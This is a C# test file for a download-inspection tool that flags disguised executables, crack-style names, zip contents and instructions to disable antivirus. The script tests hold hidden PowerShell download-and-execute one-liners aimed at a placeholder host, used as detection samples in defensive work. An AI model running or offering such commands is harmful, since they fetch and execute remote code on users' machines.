using System.IO.Compression;
using Sniffles.Core;
using Sniffles.Core.Fixes;

namespace Sniffles.Tests;

public sealed class InspectorTests : IDisposable
{
    private readonly string _root = Directory.CreateTempSubdirectory("sniffles-inspect").FullName;
    public void Dispose() => Directory.Delete(_root, true);

    private string NewFile(string name, string text = "hello")
    {
        var path = Path.Combine(_root, name);
        Directory.CreateDirectory(Path.GetDirectoryName(path)!);
        File.WriteAllText(path, text);
        return path;
    }

    private string NewZip(string name, params (string Name, string Text)[] entries)
    {
        var path = Path.Combine(_root, name);
        using var zip = ZipFile.Open(path, ZipArchiveMode.Create);
        foreach (var (entry, text) in entries)
            using (var writer = new StreamWriter(zip.CreateEntry(entry).Open())) writer.Write(text);
        return path;
    }

    private static FileVerdict Inspect(string path, Func<byte[], string, bool?>? ask = null) =>
        new FileInspector(new SignatureVerifier(), ask ?? ((_, _) => false)).Inspect(path);

    [Theory]
    [InlineData("holiday.jpg", Advice.Fine)]
    [InlineData("song.mp3", Advice.Fine)]
    [InlineData("tool.exe", Advice.Careful)]
    [InlineData("holiday.jpg.exe", Advice.Stop)]
    [InlineData("invoice.pdf   .scr", Advice.Stop)]
    [InlineData("Photoshop_2026_Crack.exe", Advice.Stop)]
    [InlineData("free-robux-generator.exe", Advice.Stop)]
    [InlineData("KMSpico.exe", Advice.Stop)]
    [InlineData("game.repack.part1.rar", Advice.Stop)]
    [InlineData("photos.rar", Advice.Careful)]
    [InlineData("setup.iso", Advice.Careful)]
    [InlineData("invoice.docm", Advice.Careful)]
    [InlineData("How to crack an egg.pdf", Advice.Fine)] // about cracks, but not a program
    [InlineData("holi\u202Egpj.exe", Advice.Stop)]
    public void Names(string name, Advice expected) => Assert.Equal(expected, Inspect(NewFile(name)).Advice);

    [Fact]
    public void A_program_dressed_up_as_a_picture_is_caught_by_its_content() => Assert.Equal(Advice.Stop, Inspect(NewFile("cat.jpg", "MZ...")).Advice);

    [Fact]
    public void Signed_programs_are_fine_whatever_the_antivirus_thinks_of_them_is_said()
    {
        var file = Path.Combine(_root, "notepad.exe");
        File.Copy(Path.Combine(Environment.SystemDirectory, "notepad.exe"), file);
        // Notepad is signed through a catalog, which works for a copy too.
        Assert.Equal(Advice.Fine, Inspect(file).Advice);
        Assert.Equal(Advice.Stop, Inspect(file, (_, _) => true).Advice);
        Assert.Contains(Inspect(file, (_, _) => null).Reasons, r => r.Text.Contains("didn't answer"));
    }

    [Theory]
    [InlineData("run.bat", "@echo off\r\necho hi", Advice.Careful)]
    [InlineData("run.bat", "powershell -w hidden iex (iwr https://x.example/a)", Advice.Stop)]
    [InlineData("run.ps1", "iex (iwr https://x.example/a)", Advice.Stop)]
    public void Scripts_are_read(string name, string text, Advice expected) => Assert.Equal(expected, Inspect(NewFile(name, text)).Advice);

    [Fact]
    public void Zips()
    {
        Assert.Equal(Advice.Fine, Inspect(NewZip("a.zip", ("cat.jpg", "x"), ("src/build.js", "x"))).Advice);
        Assert.Equal(Advice.Careful, Inspect(NewZip("b.zip", ("setup.exe", "x"))).Advice);
        Assert.Equal(Advice.Stop, Inspect(NewZip("c.zip", ("song.mp3.exe", "x"))).Advice);
        Assert.Equal(Advice.Stop, Inspect(NewZip("Game FitGirl Repack.zip", ("setup.exe", "x"))).Advice);
        Assert.Equal(Advice.Stop, Inspect(NewZip("d.zip", ("setup.exe", "x"), ("README.txt", "Turn off your antivirus before you install"))).Advice);
        Assert.Equal(Advice.Fine, Inspect(NewZip("e.zip", ("README.txt", "Turn off your antivirus"))).Advice); // nothing to run
        Assert.Equal(Advice.Stop, Inspect(NewZip("f.zip", ("x.exe", "bad")), (content, _) => content.Length == 3).Advice);
        Assert.Equal(Advice.Careful, Inspect(NewFile("broken.zip")).Advice);
    }

    [Fact]
    public void Folders_name_the_file_that_is_the_problem()
    {
        NewFile(@"game\bin\setup.exe");
        NewFile(@"game\how to install.txt", "1. Disable Windows Defender\n2. Run setup");
        var verdict = Inspect(Path.Combine(_root, "game"));
        Assert.Equal(Advice.Stop, verdict.Advice);
        Assert.StartsWith("how to install.txt", verdict.Reasons[0].Text);
        Assert.Contains(verdict.Reasons, r => r.Text.StartsWith(@"bin\setup.exe"));
    }

    [Theory]
    [InlineData("Please disable your antivirus first", true)]
    [InlineData("Turn off Real-Time Protection", true)]
    [InlineData("If your AV complains: Defender shows a false positive", true)]
    [InlineData("Add the folder to Defender exclusions", true)]
    [InlineData("Keep your antivirus up to date", false)]
    [InlineData("Close all programs before installing", false)]
    public void Requests_to_drop_your_guard(string text, bool expected) => Assert.Equal(expected, FileInspector.TellsYouToDropYourGuard(text));

    [Fact]
    public void Origin_shows_the_site_only()
    {
        var file = NewFile("setup.exe");
        Assert.Null(FileInspector.Origin(file));
        File.WriteAllText(file + ":Zone.Identifier", "[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=https://dl.example.com/a?token=hunter2\r\n");
        Assert.Equal("dl.example.com", FileInspector.Origin(file));
        File.WriteAllText(file + ":Zone.Identifier", "[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=https://fitgirl-repacks.example/a\r\n");
        Assert.Equal(Advice.Stop, Inspect(file).Advice);
    }

    [Fact]
    public void Startup_watch_learns_first_and_barks_once()
    {
        var state = new AppState(Path.Combine(_root, "state.json"));
        var old = new StartupItem("Startup entry", "Old", @"""C:\Old\1.0\old.exe"" -x");
        Assert.Empty(StartupWatch.New(state, [old]));
        Assert.Empty(StartupWatch.New(state, [old with { Command = @"""C:\Old\2.0\old.exe"" -y" }])); // updated
        var fresh = new StartupItem("Startup entry", "New", "new.exe");
        Assert.Equal([fresh], StartupWatch.New(state, [old, fresh]));
        Assert.Empty(StartupWatch.New(new AppState(Path.Combine(_root, "state.json")), [old, fresh]));
        Assert.Empty(StartupWatch.New(state, [fresh]));
        Assert.Empty(StartupWatch.New(state, [old, fresh])); // came back
        state.LastCheckup = new DateTime(2026, 1, 2);
        Assert.Equal((new DateTime(2026, 1, 2), 2), (state.LastCheckup, state.KnownStartups!.Count));
    }

    [Fact]
    public void Startup_watch_sees_this_pc()
    {
        // Another test makes a task of its own at the same time.
        static IEnumerable<StartupItem> Look() => StartupWatch.Now().Where(i => !i.Name.Contains("SnifflesTest"));
        var now = Look().ToList();
        Assert.All(now, i => Assert.False(i.Name.StartsWith(@"\Microsoft\")));
        Assert.Equal(now.Select(i => i.Id).Order(), Look().Select(i => i.Id).Order());
    }
}
